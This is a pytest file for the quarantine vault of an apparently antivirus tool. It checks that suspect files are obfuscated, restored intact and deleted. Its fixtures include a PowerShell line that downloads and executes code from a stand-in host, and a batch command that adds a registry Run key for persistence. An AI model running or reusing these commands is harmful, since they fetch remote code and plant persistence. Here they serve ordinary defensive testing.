"""Tests for QuarantineVault obfuscation, restore integrity, and deletion."""

from __future__ import annotations

from pathlib import Path

from sentinel_av.config import SentinelConfig
from sentinel_av.quarantine.vault import QuarantineVault


def test_quarantine_and_restore_roundtrip(tmp_path: Path) -> None:
    cfg = SentinelConfig(data_dir=tmp_path / "data")
    vault = QuarantineVault(cfg)

    target = tmp_path / "suspect.ps1"
    original_bytes = b"Invoke-Expression (DownloadString 'http://bad.invalid')"
    target.write_bytes(original_bytes)

    entry = vault.quarantine_file(target, reason="Test threat", severity="high")
    assert not target.exists()

    vault_file = cfg.quarantine_dir / entry.vault_filename
    assert vault_file.exists()
    # Vault payload must be obfuscated (not identical to raw threat bytes)
    assert vault_file.read_bytes() != original_bytes

    entries = vault.list_entries()
    assert len(entries) == 1
    assert entries[0].quarantine_id == entry.quarantine_id

    restored_path = vault.restore_file(entry.quarantine_id)
    assert restored_path == target
    assert target.exists()
    assert target.read_bytes() == original_bytes
    assert vault.list_entries() == []


def test_quarantine_permanent_delete(tmp_path: Path) -> None:
    cfg = SentinelConfig(data_dir=tmp_path / "data")
    vault = QuarantineVault(cfg)

    target = tmp_path / "dropper.bat"
    target.write_bytes(b"reg add HKCU\\Run /v evil /d calc.exe")

    entry = vault.quarantine_file(target, reason="Persistence", severity="medium")
    vault_file = cfg.quarantine_dir / entry.vault_filename
    assert vault_file.exists()

    assert vault.delete_entry(entry.quarantine_id) is True
    assert not vault_file.exists()
    assert vault.list_entries() == []
    assert vault.delete_entry("nonexistent") is False
